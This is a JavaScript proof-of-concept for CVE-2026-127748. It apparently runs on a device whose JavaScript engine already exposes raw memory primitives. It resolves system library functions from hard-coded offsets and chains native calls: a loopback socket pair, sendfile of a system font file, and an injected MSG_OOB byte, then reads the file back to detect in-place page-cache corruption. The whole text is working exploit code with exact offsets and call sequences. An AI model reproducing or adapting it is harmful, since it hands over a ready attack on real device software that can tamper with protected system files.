// CVE-2026-127748: sendfile a font page on loopback TCP, inject MSG_OOB,
// read the font back and look for the in-place shift in the page cache.
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const fill = (p, n, seed) => { for (let i = 0; i < n; i++) write8(p + i, (i + seed) & 0xff); };
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };

  const before = malloc(0x1000), after = malloc(0x1000);
  const saBind = malloc(16);
  write8(saBind + 0, 16); write8(saBind + 1, 2); write8(saBind + 2, 0); write8(saBind + 3, 0);
  write32(saBind + 4, 0x0100007f);
  const saOut = malloc(16); for (let i = 0; i < 16; i++) write8(saOut + i, 0);
  const salen = malloc(4); write32(salen, 16);
  const oob = malloc(1); write8(oob, 0x41);
  const filler = malloc(0x100); fill(filler, 0x100, 0x42);
  const sbytes = malloc(8); write32(sbytes, 0); write32(sbytes + 4, 0);
  const ts = malloc(16); write64(ts, 0); write64(ts + 8, 100000000);

  const socket = S(0x1bb10), bind = S(0x1d210), listen = S(0x1b710), getsockname = S(0x1d3f0);
  const connect = S(0x1cbe0), open = S(0x1bed0), read = S(0x1b8d0), lseek = S(0x1cf50);
  const sendto = S(0x1d970), sendfile = S(0x1da50), nanosleep = S(0x1d150);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'before0', addr: before, length: 64 },
    { tag: 'before3', addr: before + 0x3e8, length: 64 },
    { tag: 'after0', addr: after, length: 64 },
    { tag: 'after1', addr: after + 0x3c0, length: 64 },
    { tag: 'after2', addr: after + 0x3e0, length: 64 },
    { tag: 'after3', addr: after + 0x3e8, length: 64 },
    { tag: 'sbytes', addr: sbytes, length: 8 },
  ];

  return [
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: bind, args: [5, saBind, 16], tag: 'bind0' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: getsockname, args: [5, saOut, salen], tag: 'getsockname' },
    { address: socket, args: [2, 1, 0], tag: 'socket_cli' },
    { address: connect, args: [8, saOut, 16], tag: 'connect' },
    // first successful open gets fd 9
    { address: open, args: [str('/RY4BD8rpuW/common/font/SST-Roman.otf'), 0, 0], tag: 'f_font' },
    { address: open, args: [str('/RY4BD8rpuW/common/cert/CA_LIST.cert'), 0, 0], tag: 'f_cert' },
    { address: lseek, args: [9, 0, 0], tag: 'lseek0' },
    { address: read, args: [9, before, 0x1000], tag: 'read_before' },
    { address: sendfile, args: [9, 8, 0, 1000, 0, sbytes], stack_args: [0], tag: 'sendfile' },
    { address: sendto, args: [8, oob, 1, 1, 0, 0], tag: 'send_oob' },
    { address: sendto, args: [8, filler, 0x100, 0, 0, 0], tag: 'send_fill' },
    { address: nanosleep, args: [ts, 0], tag: 'sleep_100ms' },
    { address: lseek, args: [9, 0, 0], tag: 'lseek1' },
    { address: read, args: [9, after, 0x1000], tag: 'read_after' },
  ];
}
